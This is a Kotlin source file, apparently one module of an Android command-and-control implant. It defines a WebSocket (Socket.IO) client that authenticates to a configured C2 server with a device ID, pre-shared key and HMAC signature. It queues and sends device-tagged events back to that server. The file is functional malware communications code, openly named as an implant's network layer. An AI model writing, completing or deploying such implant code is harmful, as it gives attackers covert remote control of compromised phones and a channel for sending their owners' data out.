package com.c2.implant.net

import android.content.Context
import android.util.Log
import com.c2.implant.core.CryptoLayer
import com.c2.implant.core.DeviceAuth
import com.c2.implant.core.ImplantConfig
import com.c2.implant.core.J
import com.c2.implant.core.RouteDeriver
import io.socket.client.IO
import io.socket.client.Socket
import kotlinx.serialization.json.JsonObject
import java.net.URI
import java.security.MessageDigest
import java.util.concurrent.ConcurrentLinkedQueue
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong

class WsClient private constructor(
    private val ctx: Context,
    private val cfg: ImplantConfig,
    private val routes: RouteDeriver,
    private val counter: AtomicLong,
) {
    private val outbound = ConcurrentLinkedQueue<Pair<String, String>>()
    private val maxQueue = 100
    private var socket: Socket? = null
    private val connecting = AtomicBoolean(false)

    fun start() {
        connect()
    }

    fun stop() {
        try { socket?.disconnect() } catch (_: Throwable) {}
        socket = null
    }

    private fun wsUri(): URI {
        var base = cfg.serverUrl
        base = base.trimEnd('/')
        return URI.create(base)
    }

    private fun authPayload(): String {
        val deviceId = cfg.deviceId
        val ts = (System.currentTimeMillis() / 1000L).toString()
        val c = counter.incrementAndGet().toString()
        val bodyHash = MessageDigest.getInstance("SHA-256")
            .digest(ByteArray(0))
            .joinToString("") { "%02x".format(it) }
        val canonical = "WS\n/ws\n$ts\n$c\n$bodyHash".toByteArray()
        val key = DeviceAuth.authKey(cfg.psk, deviceId)
        val sig = CryptoLayer.hmac(key, canonical)
        val sigHex = sig.joinToString("") { "%02x".format(it) }

        val auth = J.obj()
            .put("device_id", deviceId)
            .put("psk", cfg.psk)
            .put("timestamp", ts)
            .put("counter", c)
            .put("signature", sigHex)
            .putArray(
                "protocol_versions",
                listOf(
                    kotlinx.serialization.json.JsonPrimitive(3),
                    kotlinx.serialization.json.JsonPrimitive(4)
                )
            )
            .build()
        return auth.toString()
    }

    private fun connect() {
        if (connecting.get()) return
        connecting.set(true)

        try {
            // The Java Socket.IO client requires auth to be Map<String,String>.
            // We pass the entire auth payload as a single JSON string under
            // the key "__auth_json__", and app.py's _ws_connect parses it.
            val authMap = mutableMapOf<String, String>()
            authMap["__auth_json__"] = authPayload()

            val opts = IO.Options().apply {
                transports = arrayOf("websocket", "polling")
                reconnection = true
                forceNew = true
                auth = authMap
            }

            val uri = wsUri()
            Log.i("WsClient", "attempting to connect to $uri")

            val s = IO.socket(uri, opts)

            s.on(Socket.EVENT_CONNECT) {
                Log.i("WsClient", "connected to $uri")
                connecting.set(false)
                flushQueue(s)
            }

            s.on(Socket.EVENT_DISCONNECT) { args ->
                Log.w("WsClient", "disconnected: ${args.joinToString()}")
                connecting.set(false)
            }

            s.on(Socket.EVENT_CONNECT_ERROR) { args ->
                Log.e("WsClient", "connect error: ${args.joinToString()}",
                    args.firstOrNull() as? Throwable)
                connecting.set(false)
            }

            s.on("error") { args ->
                Log.e("WsClient", "server error: ${args.joinToString()}")
            }

            s.on("ready") { args ->
                Log.i("WsClient", "ready: ${args.firstOrNull()}")
            }

            socket = s
            s.connect()

        } catch (t: Throwable) {
            Log.e("WsClient", "connect failed", t)
            connecting.set(false)
        }
    }

    private fun flushQueue(s: Socket) {
        while (true) {
            val (event, payload) = outbound.poll() ?: break
            try { s.emit(event, payload) } catch (_: Throwable) {}
        }
    }

    fun send(event: String, payload: JsonObject) {
        val withId = J.obj()
        payload.forEach { (k, v) -> withId.put(k, v) }
        withId.put("device_id", cfg.deviceId)
        val body = withId.build().toString()

        val s = socket
        if (s != null && s.connected()) {
            try {
                s.emit(event, body)
                return
            } catch (_: Throwable) {}
        }

        if (outbound.size >= maxQueue) {
            outbound.poll()
        }
        outbound.add(event to body)
    }

    companion object {
        @Volatile private var instance: WsClient? = null

        fun init(ctx: Context, cfg: ImplantConfig, routes: RouteDeriver, counter: AtomicLong): WsClient {
            val c = instance ?: WsClient(ctx.applicationContext, cfg, routes, counter)
                .also { instance = it }
            c.start()
            return c
        }

        fun get(): WsClient? = instance
    }
}